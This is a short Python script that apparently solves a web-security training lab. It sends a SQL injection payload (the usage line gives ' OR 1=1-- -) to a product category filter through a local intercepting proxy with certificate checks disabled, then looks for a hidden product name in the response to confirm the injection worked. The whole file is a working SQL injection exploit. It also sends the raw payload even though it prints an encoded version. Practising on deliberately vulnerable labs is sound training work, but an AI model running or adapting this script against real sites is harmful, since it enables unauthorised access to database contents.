import requests
import sys
import urllib3
import urllib
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def sqli_where_clause(s,url,payload):
	path="/filter?category="
	payload_enc=urllib.parse.quote(payload)
	print(payload_enc)
	r=s.get(url+path+payload,verify=False,proxies=proxies)
	print(r.text)
	if "Packaway Carport" in r.text:
		print("[+] Congratulations Sqli payload was successful")
	else:
		print("[+] Payload was not successful")

if __name__ == "__main__":
	if len(sys.argv) != 3:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com ' OR 1=1-- -")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	payload=sys.argv[2]
	print(payload)
	s=requests.Session()
	sqli_where_clause(s,url,payload)

